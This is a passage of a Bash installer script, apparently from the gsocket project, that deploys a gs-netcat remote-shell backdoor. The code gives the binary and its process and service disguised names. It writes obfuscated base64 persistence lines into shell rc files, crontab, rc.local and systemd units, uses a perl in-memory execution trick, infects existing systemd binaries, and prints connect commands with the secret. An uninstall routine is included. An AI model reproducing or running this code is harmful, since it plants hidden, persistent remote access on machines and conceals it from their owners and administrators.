	elif [[ "$osname" == *Darwin* ]]; then
		OSNAME="osx"
	elif [[ "$osname" == *OpenBSD* ]]; then
		OSNAME="openbsd"
	fi

	# Unset so that test_dstbin() can test -g parameter without exiting.
	unset GSNC
	unset OSARCH
	unset SRC_PKG
	# User supplied OSARCH
	[[ -n "$GS_OSARCH" ]] && OSARCH="$GS_OSARCH"

	if [[ -z "$OSARCH" ]]; then
		if [[ $OSNAME == "linux" ]]; then 
			if [[ "$arch" == "i686" ]] || [[ "$arch" == "i386" ]]; then
				OSARCH="i386"
			elif [[ "$arch" == "x86_64" ]]; then
				OSARCH="x86_64"
			elif [[ "$arch" == *"armv6"* ]]; then
				OSARCH="arm6"
			elif [[ "$arch" == *"armv7l" ]]; then
				OSARCH="arm7"
			elif [[ "$arch" == *"armv"* ]]; then
				OSARCH="arm" # RPI-Zero / RPI 4b+
			elif [[ "$arch" == "aarch64" ]]; then
				OSARCH="aarch64"
			elif [[ "$arch" == "x86_64" ]]; then
				OSARCH="x86_64"
			elif [[ "$arch" == "mips64" ]]; then
				OSARCH="mips64"
				is_le && OSARCH="mipsel32"
			elif [[ "$arch" == *mips* ]]; then
				OSARCH="mips32"
				is_le && OSARCH="mipsel32"
			elif [[ "$arch" == *"ppc"* ]]; then
				if is_64bit; then
					OSARCH="powerpc64"
					is_le && OSARCH="powerpc64le"
				else
					OSARCH="powerpc"
					is_le && OSARCH="powerpcle"
				fi
			fi
			[[ -n "$OSARCH" ]] && OSARCH+="-linux"
		elif [[ $OSNAME == "osx" ]]; then
			if [[ "$arch" == "arm64" ]]; then
				OSARCH="arm64" # M1
			else
				OSARCH="x86_64"
			fi
			OSARCH+="-osx"
		elif [[ ${OSNAME,,} == *freebsd* ]]; then
				OSARCH="x86_64-freebsd"
		elif [[ ${OSNAME,,} == *openbsd* ]]; then
				OSARCH="x86_64-openbsd"
		elif [[ ${OSNAME,,} == *cygwin* ]]; then
			OSARCH="i686-cygwin"
			[[ "$arch" == "x86_64" ]] && OSARCH="x86_64-cygwin"
		fi
	fi # -z $OSARCH

	if [[ $OSARCH == "x86_64-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-x86_64"
	elif [[ $OSARCH == "i386-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-i686"
	elif [[ $OSARCH == "arm7-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-armv7l"
	elif [[ $OSARCH == "arm6-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-armv6"
	elif [[ $OSARCH == "arm-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-arm"
	elif [[ $OSARCH == "aarch64-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-aarch64"
	elif [[ $OSARCH == "mips64-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-mips64"
	elif [[ $OSARCH == "mips32-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-mips32"
	elif [[ $OSARCH == "mipsel32-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-mipsel"
	elif [[ $OSARCH == "powerpc64-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-powerpc64"
	elif [[ $OSARCH == "powerpc64le-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-powerpc64le"
	elif [[ $OSARCH == "powerpc-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-powerpc"
	elif [[ $OSARCH == "powerpcle-linux" ]]; then
		SRC_PKG="gs-netcat_mini-linux-powerpcle"
	elif [[ $OSARCH == "x86_64-osx" ]]; then
		SRC_PKG="gs-netcat_mini-macOS-arm64"
		# SRC_PKG="gs-netcat_mini-macOS-x86_64" # GH runner for x86_64 no longer supported. Fall-back to arm64 which works on both x86_64 with Rosetta.
	elif [[ $OSARCH == "arm64-osx" ]]; then
		SRC_PKG="gs-netcat_mini-macOS-arm64"
	elif [[ $OSARCH == "x86_64-freebsd" ]]; then
		SRC_PKG="gs-netcat_mini-freebsd-x86_64"
	elif [[ $OSARCH == "x86_64-openbsd" ]]; then
		SRC_PKG="gs-netcat_mini-openbsd-x86_64"
	elif [[ $OSARCH == "x86_64-cygwin" ]]; then
		SRC_PKG="x86_64-cygwin"
	elif [[ $OSARCH == "i686-cygwin" ]]; then
		SRC_PKG="i686-cygwin"
	else
		OSARCH="x86_64-linux"
		WARN "Unsupported OS/Architecture: ${CW}${arch}-${OSNAME}${CN}. Using ${CDY}${OSARCH}${CN}"
		SRC_PKG="gs-netcat_mini-linux-x86_64"
	fi

	if command -v curl >/dev/null; then
		DL_CMD="$DL_CRL"
	elif command -v wget >/dev/null; then
		DL_CMD="$DL_WGT"
	elif [[ -z "$GS_USELOCAL" ]]; then
		# errexit "Need curl or wget."
		FAIL_OUT "Need curl or wget. Try ${CM}apt install curl${CN}"
		errexit
	fi

	[[ $GS_DL == "wget" ]] && DL_CMD="$DL_WGT"
	[[ $GS_DL == "curl" ]] && DL_CMD="$DL_CRL"
	if [[ "$DL_CMD" == "$DL_CRL" ]]; then
		IS_USE_CURL=1
		### Note: need -S (--show-errors) to process 404 for CF webhooks.
		DL=("curl" "-fsSL" "--connect-timeout" "7" "-m900" "--retry" "3")
		[[ -n $GS_DEBUG ]] && DL+=("-v")
		[[ -n $GS_NOCERTCHECK ]] && DL+=("-k")
	elif [[ "$DL_CMD" == "$DL_WGT" ]]; then
		IS_USE_WGET=1
		### Note: Dont use -q: Need errors to process 404 for CF webhooks
		# Read-timeout is 900 seconds by default.
		DL=("wget" "-O-")
		wget --help 2>&1 | grep -qFm1 connect && DL+=("--connect-timeout=7" "--dns-timeout=7")
		[[ -n $GS_NOCERTCHECK ]] && DL+=("--no-check-certificate")
	else
		# Can happen if deploy-all.sh when no curl/wget
		# but we still want to do a webhook.
		DL=("false")   # Should not happen
	fi

	[ -n "$S" ] && gs_access_memexec

	# Ignore $HOME and try to use HOME from /etc/passwd first
	phome="$(grep -m1 ^"$(whoami)" /etc/passwd 2>/dev/null | cut -d: -f6)"
	[ -n "$phome" ] && [ "$phome" != "$HOME" ] && HOME="$phome"

	[ -z "$HOME" ] && WARN "HOME not set. Try ${CDC}export HOME=<users home directory>${CN}"

	# HOME does not exist. Check if CWD looks like a home.
	[ -n "$HOME" ] && [ ! -d "$HOME" ] && {
		phome="$(pwd)"
		{ [ -e "${phome}/.config" ] || [ -e "${phome}/.bash_history" ]; } && {
			WARN "HOME=$HOME does not exist. Using HOME=$phome instead."
			HOME="$phome"
		}
	}
	# => Do the best you can if no HOME exists.

	# Docker does not set USER
	[[ -z "$USER" ]] && USER=$(id -un)
	[[ -z "$UID" ]] && UID=$(id -u)

	# check that xxd is working as expected (alpine linux does not have -r option)
	[[ -z "$GS_NOENC" ]] && {
		try_encode "base64" "base64 -w0" "base64 -d"
		try_encode "xxd" "xxd -ps -c1024" "xxd -r -ps"
	}
	DEBUGF "ENCODE_STR='${ENCODE_STR}'"

	# Defaults
	# Set GS_BIN if GS_NAME is forced by user without forcing GS_BIN.
	# [ -n "$GS_NAME" ] && [ -z "$GS_BIN" ] && GS_BIN="${GS_NAME}" # DISABLED because we like to disassociate process with file.
	str="${GS_BIN##*/}"
	if [[ -n "$str" ]]; then
		BIN_HIDDEN_NAME="${str}"
		BIN_HIDDEN_NAME_RM+=("${str}")
		service="$GS_SERVICE"
		[[ -z "$service" ]] && service="$str"
		# Only check for _this_ binary to allow double installs
		bin_hidden_name_arr=("${BIN_HIDDEN_NAME}")
	else
		BIN_HIDDEN_NAME="${BIN_HIDDEN_NAME_DEFAULT}"
	fi
	BIN_HIDDEN_NAME_RX=$(echo "$BIN_HIDDEN_NAME" | sed 's/[^a-zA-Z0-9]/\\&/g')
	
	if [[ -n $GS_NAME ]]; then
		PROC_HIDDEN_NAME="${GS_NAME}"
		# PROC_HIDDEN_NAME_RX+="|$(echo "$GS_NAME" | sed 's/[^a-zA-Z0-9_-]/\\&/g')"
	else
		PROC_HIDDEN_NAME="$PROC_HIDDEN_NAME_DEFAULT"
	fi

	CONFIG_DIR_NAME="${CONFIG_DIR_NAME_DEFAULT}"
	[ -n "$DSTDIR" ] && unset config_dir_name_arr

	SERVICE_HIDDEN_NAME="${service:-$SERVICE_HIDDEN_NAME_DEFAULT}"
	SERVICE_HIDDEN_NAME="${SERVICE_HIDDEN_NAME%%.*}"

	unset LDSO
	# DISABLED because ld-linux.so loading of static bins (gsnc-stealth) wont work :/
	# Can be patched with patchelf to add vdso.so but wont work on upx packed bins.
	# [[ "$OSNAME" == *linux* ]] && [[ -z "$S" ]] && {
	# 	LDSO="$(echo /lib64/ld-*.so.*)"
	# 	[[ ! -f "${LDSO}" ]] && LDSO="$(echo /lib/ld-*.so.*)"
	# 	[[ ! -f "${LDSO}" ]] && unset LDSO
	# }

	if [[ $OSNAME == "osx" ]]; then
		# on OSX 'pkill' and 'killall' match the process (argv[0]) whereas on Unix
		# they match the binary name.
		WARN "OSX is least supported. GS_UNDO= may not work. Check manually"
		KL_CMD="killall"
		KL_NAME="${PROC_HIDDEN_NAME}"
		KL_CMD_RUNCHK_UARG=("-0" "-u${USER}")
	elif command -v pkill >/dev/null; then
		KL_CMD="pkill"
		KL_NAME="${BIN_HIDDEN_NAME_RX}"
		KL_CMD_RUNCHK_UARG=("-0" "-x" "-U${UID}")
	elif command -v killall >/dev/null; then
		KL_CMD="killall"
		KL_NAME="${BIN_HIDDEN_NAME}"
		# cygwin's killall needs the name (not the uid)
		KL_CMD_RUNCHK_UARG=("-0" "-u${USER}")
	fi

	# $PATH might be set differently in crontab/.profile. Use
	# absolute path to binary instead:
	KL_CMD_BIN="$(command -v "$KL_CMD")"
	[[ -z $KL_CMD_BIN ]] && {
		# set to something that returns 'false' so that we dont
		# have to check for empty string in crontab/.profile
		# (e.g. skip checking if already running and always start)
		KL_CMD_BIN="$(command -v false)"
		[[ -z $KL_CMD_BIN ]] && KL_CMD_BIN="/bin/does-not-exit"
		WARN "No pkill or killall found."
	}

	RCLOCAL_DIR="${GS_PREFIX}/etc"
	RCLOCAL_FILE="${RCLOCAL_DIR}/rc.local"

	# Create a list of potential rc-files.
	# - .bashrc is often, but not always, included by .bash_profile [IGNORE]
	# - .bash_login is ignored if .bash_profile exists
	# - $SHELL might not be set (if /bin/sh was gained by RCE)
	[[ -f ~/.zshrc ]] && RC_FN_LIST+=(".zshrc")
	if [[ -f ~/.bashrc ]]; then
		RC_FN_LIST+=(".bashrc")
		# Assume .bashrc is loaded by .bash_profile and .profile
	else
		# HERE: not bash or .bashrc does not exist
		if [[ -f ~/.bash_profile ]]; then
			RC_FN_LIST+=(".bash_profile")
		elif [[ -f ~/.bash_login ]]; then
			RC_FN_LIST+=(".bash_login")
		fi
	fi
	[[ -f ~/.profile ]] && RC_FN_LIST+=(".profile")
	[[ ${#RC_FN_LIST[@]} -eq 0 ]] && RC_FN_LIST+=(".profile")

	[[ -d "${GS_PREFIX}/etc/systemd/system" ]] && SERVICE_DIR="${GS_PREFIX}/etc/systemd/system"
	[[ -d "${GS_PREFIX}/lib/systemd/system" ]] && SERVICE_DIR="${GS_PREFIX}/lib/systemd/system"
	WANTS_DIR="${GS_PREFIX}/etc/systemd/system" # always this
	SERVICE_FILE="${SERVICE_DIR}/${SERVICE_HIDDEN_NAME}.service"

	CRONTAB_DIR="${GS_PREFIX}/var/spool/cron/crontabs"
	[[ ! -d "${CRONTAB_DIR}" ]] && CRONTAB_DIR="${GS_PREFIX}/etc/cron/crontabs"

	UNINST_CMD="$DL_CMD"
	[[ -n "$GS_USELOCAL" ]] && UNINST_CMD="./deploy-all.sh"

	[[ $SHELL == *"nologin"* ]] && unset SHELL
	[[ $SHELL == *"jail"* ]] && unset SHELL  # /usr/local/cpanel/bin/jailshell
	[[ $SHELL == *"noshell"* ]] && unset SHELL  #  /usr/local/cpanel/bin/noshell
	[[ $SHELL == *"/dev/null"* ]] && unset SHELL
	# Test that shell is a good shell.
	[[ -n $SHELL ]] && [[ "$("$SHELL" -c "echo TRUE" 2>/dev/null)" != "TRUE" ]] && unset SHELL

	command -v getprop >/dev/null && getprop &>/dev/null && {
		IS_ANDROID=1
		# On Android bincrypter wont work:
		# - exec(/proc/self/fd/3) fails
		# - bad syscall will send SIGSYS and then SIGKILL (seccomp).
		# FIXME: Have a fallback in bincrypter to work if perl's exec fails (use /dev/shm or /tmp)
		unset GS_BC
	}
	# Check that the resolver is working at the time of installation:
	[ -z "$GS_HOST" ] && {
		unset str
		# FIXME: Should resolve GS_DOMAIN and GS_HOST here
		# or permit gs-netcat to test-resolve this via DNSSEC path
		# and return exit code to determine if GS_HOST_MASTER_IP should be used.
		if command -v dig >/dev/null; then
			str="$(dig +short github.com)"
		elif command -v getent >/dev/null; then
			# getent ahostsv4 is not available on all systems.
			getent ahostsv4 "github.com" >/dev/null 2>/dev/null && str="success"
		elif command -v perl >/dev/null; then
			perl -e 'exit(defined(gethostbyname(shift)) ? 0 : 1)' github.com && str="success"
		else
			str="cant-test-resolver" # fallthrough dummy
		fi
		# If resolver is not working then use GS_HOST_MASTER_IP
		[ -z "$str" ] && GS_HOST="${GS_HOST_MASTER_IP}"
		# Musl's static resolver _will fail_ on Android. Use static IP instead:
		[ -z "$GS_HOST" ] && [ -n "$IS_ANDROID" ] && GS_HOST="${GS_HOST_MASTER_IP}"
		export GS_HOST
	}

	DEBUGF "DL=${DL[*]}"
	DEBUGF "URL=${URL_BIN}/${SRC_PKG}"
}

mk_encode() {
	local str
	str="2>/dev/null >/dev/null #${BIN_HIDDEN_NAME}${_ESC_CLEARLN}"
	if [[ -n "$ENCODE_STR" ]]; then 
		echo "{ echo $(echo "$1"|${ENCODE_STR})|${DECODE_STR}|bash;} ${str}"
	else
		echo "${1} ${str}"
	fi
}

init_setup()
{
	local str

	if [[ -n "$GS_PREFIX" ]]; then
		# Debuggin and testing into separate directory
		mkdir -p "${GS_PREFIX}/etc" 2>/dev/null
		mkdir -p "${GS_PREFIX}/usr/sbin" 2>/dev/null
		mkdir -p "${GS_PREFIX}${HOME}" 2>/dev/null
		if [[ -f "${HOME}/${RC_FN_LIST[1]}" ]]; then
			cp -p "${HOME}/${RC_FN_LIST[1]}" "${GS_PREFIX}${HOME}/${RC_FN_LIST[1]}"
		fi
		cp -p /etc/rc.local "${GS_PREFIX}/etc/"
	fi

	# Find out which directory is writeable
	init_dstbin
	DSTBIN_EXEC_ARR=()
	[[ -n "$LDSO" ]] && DSTBIN_EXEC_ARR=("${LDSO}")
	DSTBIN_EXEC_ARR+=("${DSTBIN}")

	unset NOTE_DONOTREMOVE
	[ -n "$GS_NOTE" ] && NOTE_DONOTREMOVE="# DO NOT REMOVE THIS LINE. SEED PRNG. # ${BIN_HIDDEN_NAME}${_ESC_CLEARLN}"

	# There is no reliable way to check if a process is running:
	# - Process might be running under different name. Especially OSX checks for the orginal name
	#   but not the hidden name.
	# - pkill or killall may have moved.
	# The best we can do:
	# 1. Try pkill/killall _AND_ daemon is running then do nothing.
	# 2. Otherwise start gs-dbus as DAEMON. The daemon will exit (fully) if GS-Address is already in use.
	unset PROFILE_LINE CRONTAB_LINE
	if [[ $OSNAME == "linux" ]]; then
		[[ -n "$LDSO" ]] && str="${LDSO} "
		# Under Linux the gsnc binary check's itself and exits if already running.
		PROFILE_LINE="${str}'${DSTBIN}'"
		CRONTAB_LINE="${str}'${DSTBIN}'"
		RCLOCAL_LINE="${str}'${DSTBIN}'"
	else 
		RCLOCAL_LINE="'${DSTBIN}' 2>/dev/null" # Only executed ONCE at bootup
		PROFILE_LINE="${KL_CMD_BIN} ${KL_CMD_RUNCHK_UARG[*]} '${KL_NAME}' 2>/dev/null || '${DSTBIN}' 2>/dev/null"
		# CRONTAB_LINE="@reboot '${DSTBIN}' 2>/dev/null"
		CRONTAB_LINE="${KL_CMD_BIN} ${KL_CMD_RUNCHK_UARG[*]} '${KL_NAME}' 2>/dev/null || '${DSTBIN}' 2>/dev/null"
	fi

	RCLOCAL_LINE="$(mk_encode "$RCLOCAL_LINE")"
	PROFILE_LINE="$(mk_encode "$PROFILE_LINE")"
	CRONTAB_LINE="$(mk_encode "$CRONTAB_LINE")"
	# crontab persistency is disabled:
	[ -n "$GS_NOCRONTAB" ] && unset CRONTAB_LINE

	DEBUGF "DSTBIN_EXEC_ARR=${DSTBIN_EXEC_ARR[*]}"
}

_config2bin_memexec() {
	local src="$1"
	local dst="$2"

	[[ "$src" != "$dst" ]] && return 255

	GS_CONFIG_WRITE="${dst}" LANG=C perl '-e$^F=255;for(319,279,385,4314,4354){($f=syscall$_,$",0)>0&&last};open($o,">&=".$f);print$o(<STDIN>);exec{"/proc/$$/fd/$f"}"/usr/bin/python3";exit 255' <"$src" &>/dev/null || return 255

	return 0
}

# Execute 'src' to create configuration and add it to 'dst'.
# config2bin src dst ARGS
# 'src' must be executeable.
_config2bin_tmpfile() {
	local src="$1"
	local dst="$2"
	local dst_final
	local exec_arr=()

	[[ "$src" == "$dst" ]] && {
		# Identical => make temporary copy first (because we can not append
		# data to a binary that is currently being executed/loaded)
		dst_final="${dst}"
		dst="${src}.tmp"
		_ts_add_pdir "${dst_final}"
	}

	[[ ! -f "${dst}" ]] && {
		_ts_add_pdir "${dst}"
		cp -p "${src}" "${dst}" || return 255
	}

	[[ -n "$LDSO" ]] && exec_arr=("$LDSO")
	exec_arr+=("${src}")
	GS_CONFIG_WRITE="${dst}" "${exec_arr[@]}" || return 255
	[ -n "$dst_final" ] && {
		cat "${dst}" >"${dst_final}"
		rm -f "${dst:?}" # .tmp file
	}

	return 0
}

_config2bin_withenv() {
	[ -n "$GS_MEMEXEC" ] && {
		_config2bin_memexec "$@" && return 0
		_GS_MEMEXEC_FAILED=1
	}
	SKIP_OUT "memexec() is not available."
	echo -en "Adding configuration (second attempt)................................."
	GS_MEMEXEC='' _config2bin_tmpfile "$@" && return 0
}

config2bin() {
	local src="$1"
	local dst="$2"
	local opts="$3"
	local proc_hidden_name="$4"

	GS_PROC_HIDDENNAME="${proc_hidden_name}" GS_ARGS="${opts}" TERM=xterm-256color GS_CCG="${GS_CCG}" GS_SYSTEMD_ARGV_MATCH="${GS_SYSTEMD_ARGV_MATCH}" GS_WORKDIR="${GS_WORKDIR}" GS_DOMAIN="${GS_DOMAIN}" GS_PORT="${GS_PORT}" GS_HOST="${GS_HOST}" GS_BEACON="${GS_BEACON}" GS_FFPID="${GS_FFPID}" GS_MEMEXEC="${GS_MEMEXEC}" GS_REEXEC="${GS_REEXEC}" GS_STEALTH=1 GS_SECRET="${GS_SECRET:?}" _config2bin_withenv "$src" "$dst"
}

# Load configuration from TARGET by executing EXE.
# exe target
bin2config() {
	local exe="$1"
	local bin="$2" # can be empty
	local exec_arr=()

	unset GS_CONFIG_SECRET
	unset GS_CONFIG_PROC_HIDDENNAME
	unset GS_CONFIG_NOT_FOUND
	unset GS_CONFIG_BEACON
	unset GS_CONFIG_HOST
	unset GS_CONFIG_PORT
	unset GS_CONFIG_REEXEC
	[ ! -f "${exe}" ] && return 255
	[ -n "$bin" ] && [ ! -f "${bin}" ] && return 255

	[[ -n "$LDSO" ]] && exec_arr=("$LDSO")
	exec_arr+=("${exe:?}")
	eval "$(GS_STEALTH=1 GS_CONFIG_READ="${bin}" GS_CONFIG_CHECK=1 "${exec_arr[@]}" -h 2>/dev/null | grep ^GS_CONFIG_)"
	[[ -z "$GS_CONFIG_SECRET" ]] && return 255
	DEBUGF "Found: $exe"
	return 0
}

uninstall_rm()
{
	[ -n "$GS_DRYRUN" ] && return
	[[ -z "$1" ]] && return
	[[ ! -f "$1" ]] && return # return if file does not exist

	echo "Removing $1..."
	xrm "$1" 2>/dev/null
}

uninstall_bin_rm() {
	bin2config "$1" && [[ -n "$GS_CONFIG_PROC_HIDDENNAME" ]] && UNINST_PROC_HN_ARR+=("$GS_CONFIG_PROC_HIDDENNAME")
	uninstall_rm "$@"
}

uninstall_rmdir()
{
	[ -n "$GS_DRYRUN" ] && return
	[[ -z "$1" ]] && return
	[[ ! -d "$1" ]] && return # return if file does not exist

	xrmdir "$1" 2>/dev/null || return
	# Only output if we were successfull:
	echo "Removing $1..."
}

uninstall_rc()
{
	local hname
	local fn
	hname="$2"
	fn="$1"

	[ -n "$GS_DRYRUN" ] && return
	[[ ! -f "$fn" ]] && return # File does not exist

	grep -q -F -e "null #${hname}" \
		-e "# DO NOT REMOVE THIS LINE. SEED PRNG. # ${hname}" \
		"$fn" &>/dev/null || return # not installed

	mk_file "$fn" || return

	echo "Removing ${fn}..."
	D="$(grep -v -F -e "null #${hname}" \
		-e "# DO NOT REMOVE THIS LINE. SEED PRNG. # ${hname}" \
		"$fn")"
	echo "$D" >"${fn}" || return

	[[ ! -s "${fn}" ]] && rm -f "${fn:?}" 2>/dev/null # delete zero size file
}

uninstall_service()
{
	local dir
	local sn
	local sf
	dir="$1"
	sn="$2"
	sf="${dir}/${sn}.service"

	[ -n "$GS_DRYRUN" ] && return
	[[ ! -f "${sf}" ]] && return
	[[ $UID -ne 0 ]] && {
		echo -e "${CDY}WARN${CN}: Disinfecting ${CDY}${sf}${CN}...FAILED. Need to be root."
		return 255
	}

	command -v systemctl >/dev/null && {
		ts_add_systemd "${WANTS_DIR}/multi-user.target.wants"
		systemctl disable "${sn}" 2>/dev/null
	}

	grep -Fqm1 oneshot "${sf}" 2>/dev/null || UNINST_IS_SYSTEMD_SIMPLE=1

	uninstall_rm "${sf}"
}

uninstall_systemd_infect() {
	local name="$1"
	local fn="$2"
	local bn
	
	[ -n "$GS_DRYRUN" ] && return
	[[ ! -f "${fn} " ]] && return 0
	[[ $UID -ne 0 ]] && {
		echo -e "${CDY}WARN${CN}: Disinfecting ${fn}...FAILED. Need to be root."
		return 255
	}

	bn=$(basename "${fn}")

	xmv "${fn} " "${fn}"
	cmd_kill_arr+=("${bn}")
}

# Rather important function especially when testing and developing this...
uninstall()
{
	local hn
	local fn
	local cn

	{ [ -z "$GS_BIN" ] || [ -z "$GS_NAME" ]; } && WARN "Only removing default installs. ${CF}[GS_BIN= and GS_NAME= are not set]${CN}"

	cmd_kill_arr=("${BIN_HIDDEN_NAME}")
	for hn in "${BIN_HIDDEN_NAME_RM[@]}"; do
		for cn in "${CONFIG_DIR_NAME_RM[@]}"; do
			uninstall_bin_rm "${GS_PREFIX}${HOME}/.config/${cn}/${hn}"
			uninstall_rm "${GS_PREFIX}${HOME}/.config/${cn}/${hn}.dat"  # SEC_NAME
		done
		uninstall_bin_rm "${GS_PREFIX}/usr/bin/${hn}"  # obsolete
		uninstall_bin_rm "${GS_PREFIX}/usr/sbin/${hn}"
		uninstall_bin_rm "/dev/shm/${hn}"
		uninstall_bin_rm "/tmp/.gsusr-${UID}/${hn}"
		uninstall_bin_rm "${PWD}/${hn}"

		uninstall_rm "${RCLOCAL_DIR}/${hn}.dat"  # SEC_NAME
		uninstall_rm "${GS_PREFIX}/usr/bin/${hn}.dat" # SEC_NAME

		uninstall_rm "/dev/shm/${hn}.dat" # SEC_NAME
		uninstall_rm "/tmp/.gsusr-${UID}${hn}.dat" # SEC_NAME

		uninstall_rm "${PWD}/${hn}.dat" # SEC_NAME

		# Remove from login script
		for fn in ".bash_profile" ".bash_login" ".bashrc" ".zshrc" ".profile"; do
			uninstall_rc "${GS_PREFIX}${HOME}/${fn}" "${hn}"
		done 
		uninstall_rc "${GS_PREFIX}/etc/rc.local" "${hn}"

		## Systemd's gs-dbus.dat
		uninstall_rm "${SERVICE_DIR}/${hn}.dat"  # SYSTEMD_SEC_FILE / SEC_NAME
	done
	unset fn

	for hn in "${SERVICE_HIDDEN_NAME}" "${service_hidden_name_arr_rm[@]}"; do
		uninstall_service "${SERVICE_DIR}" "${hn}" # SERVICE_HIDDEN_NAME
	done

	for cn in "${CONFIG_DIR_NAME_RM[@]}"; do
		uninstall_rmdir "${GS_PREFIX}${HOME}/.config/${cn}"
	done
	uninstall_rmdir "${GS_PREFIX}${HOME}/.config"
	uninstall_rmdir "/tmp/.gsusr-${UID}"

	# Remove crontab
	local patterns=()
	for str in "${BIN_HIDDEN_NAME_RM[@]}"; do
		patterns+=(-e "null #${str}")
		patterns+=(-e "# DO NOT REMOVE THIS LINE. SEED PRNG. # ${str}")
	done
	if [[ $OSNAME != "osx" ]] && command -v crontab >/dev/null; then
		ct="$(crontab -l 2>/dev/null)"
		if printf '%s\n' "$ct" | grep -q -F "${patterns[@]}"; then
			[[ $UID -eq 0 ]] && mk_file "${CRONTAB_DIR}/root"
			echo "Removing from crontab..."
			printf '%s\n' "$ct" | grep -v -F "${patterns[@]}" | crontab - 2>/dev/null
		fi
	fi

	i=0
	while [[ $i -lt "${#INFECT_BIN_NAME_ARR[@]}" ]]; do
		uninstall_systemd_infect "${INFECT_SYSCTL_NAME_ARR[$i]}" "${INFECT_BIN_NAME_ARR[$i]}"
		((i++))
	done

	echo -e "${CG}Uninstall complete.${CN}"

	[ -n "$systemd_kill_cmd" ] && {
		[ -z "$GS_DRYRUN" ] && systemctl daemon-reload 2>/dev/null
		[ -n "$UNINST_IS_SYSTEMD_SIMPLE" ] && echo -e "--> Use ${CM}${systemd_kill_cmd}${CN} to terminate all running shells."
	}

	[[ ${#UNINST_PROC_HN_ARR[@]} -gt 0 ]] && {
		# FIXME: One day check that all these processes are the correct ones:
		echo -e "--> Verify and manually terminate all running shells:${CM}"
		for p in "${UNINST_PROC_HN_ARR[@]}"; do
			echo "    ps -eF f | grep -F '$p' | grep -v 'grep '"
		done
		echo -en "${CN}"
	}

	exit_code 0
}

SKIP_OUT()
{
	echo -e "[${CY}SKIPPING${CN}]"
	[[ -n "$1" ]] && echo -e "--> $*"
}

OK_OUT()
{
	echo -e "......[${CG}OK${CN}]"
	[[ -n "$1" ]] && echo -e "--> $*"
	return 0
}

FAIL_OUT()
{
	echo >&2 -e "..[${CR}FAILED${CN}]"
	for str in "$@"; do
		echo >&2 -e "--> $str"
	done
}

WARN()
{
	echo -e "--> ${CY}WARNING: ${CN}$*"
}

WARN_EXECFAIL_SET()
{
	[[ -n "$WARN_EXECFAIL_MSG" ]] && return # set it once (first occurance) only
	WARN_EXECFAIL_MSG="CODE=${1} (${2}): ${CY}$(uname -n -m -r)${CN}"
}

WARN_EXECFAIL()
{
	[[ -z "$WARN_EXECFAIL_MSG" ]] && return
	[[ -n "$ERR_LOG" ]] && echo -e "${CDR}${ERR_LOG}${CN}"
	echo -en "${CDR}"
	ls -al "${DSTBIN}"
	echo -e "${CN}--> ${WARN_EXECFAIL_MSG}
--> GS_OSARCH=${OSARCH}
--> GS_DSTDIR=${DSTBIN%/*}
--> Try to set ${CDC}export GS_DEBUG=1${CN} and deploy again.
--> Please send that output to ${CM}root@proton.thc.org${CN} to get it fixed.
--> Alternatively, try the static binary from
--> ${CB}https://github.com/hackerschoice/gsocket/releases${CN}
--> ${CDC}chmod 755 gs-netcat; ./gs-netcat -ilv${CN}."
}

HOWTO_CONNECT_OUT()
{
	local str
	local xstr
	local opt="-i"

	[[ -n $GS_HOST ]] && str+="GS_HOST=$GS_HOST "
	[[ -n $GS_BEACON ]] && {
		opt+="w"
		xstr="GS_ARGS='-w' "
	}
	# After all install attempts output help how to uninstall
	echo -e "--> To uninstall use ${CM}GS_UNDO=1 ${UNINST_CMD}${CN}"
	echo -e "--> To connect use one of the following
--> ${CM}${str}gs-netcat -s \"${GS_SECRET}\" ${opt}${CN}
--> ${CM}${str}${xstr}S=\"${GS_SECRET}\" ${DL_CRL}${CN}
--> ${CM}${str}${xstr}S=\"${GS_SECRET}\" ${DL_WGT}${CN}"
}


gs_secret_reload_systemd_infect() {
	local bin

	[[ -z $GS_INFECT ]] && return 255

	for bin in "${INFECT_BIN_NAME_ARR[@]}"; do
		[[ ! -f "${bin} " ]] && continue
		bin2config "${bin}" && {
			INFECTED_BIN_NAME="${bin}"
			unset DSTBIN
			unset DSTBIN_EXEC_ARR
			unset PROC_HIDDEN_NAME
			return 0
		}
	done

	return 255
}

gs_secret_load_user() {
	local f d

	[ -n "$GS_DSTDIR" ] && {
		for f in "${bin_hidden_name_arr[@]}"; do
			fn="${GS_PREFIX}${GS_DSTDIR}/${f}"
			DEBUGF "Checking ${fn}"
			[[ -f "${fn}" ]] && bin2config "${fn}" && { DSTBIN="${fn}"; return 0; }
		done

		return 255
	}

	for d in "${config_dir_name_arr[@]}"; do
		for f in "${bin_hidden_name_arr[@]}"; do
			fn="${GS_PREFIX}${HOME}/.config/${d}/${f}"
			DEBUGF "Checking ${fn}"
			[[ -f "${fn}" ]] && bin2config "${fn}" && { DSTBIN="${fn}"; return 0; }
		done
	done

	return 255
}

gs_secret_load_system() {
	local d

	d="${GS_DSTDIR:-/usr/sbin}"
	for f in "${bin_hidden_name_arr[@]}"; do
		fn="${d}/${f}"
		DEBUGF "Checking ${fn}"
		[[ -f "${fn}" ]] && bin2config "${fn}" && { DSTBIN="${fn}"; return 0; }
	done

	return 255
}

exit_installed() {
	WARN "Already installed."

	GS_SECRET="$GS_CONFIG_SECRET"
	GS_BEACON="$GS_CONFIG_BEACON"
	# GS_PORT="$GS_CONFIG_PORT"
	GS_HOST="$GS_CONFIG_HOST"
	PROC_HIDDEN_NAME="$GS_CONFIG_PROC_HIDDENNAME"
	show_install_config
	HOWTO_CONNECT_OUT
	exit_code 0
}

# Try to load a GS_SECRET
gs_secret_reload() {
	local fn f d
	gs_secret_reload_systemd_infect && exit_installed

	# systemd-install not found.
	# Try to load from binary if it exists:
	# User may set DSTDIR= and GS_NAME=
	[[ -f "${DSTBIN:?}" ]] && bin2config "${DSTBIN}" && exit_installed

	# If GS_DSTDIR is set then look _only_ in the GS_DSTDIR
	gs_secret_load_user && exit_installed
	gs_secret_load_system && exit_installed
}

# Return 200 if already infected.
# Return 0 on success.
infect_bin() {
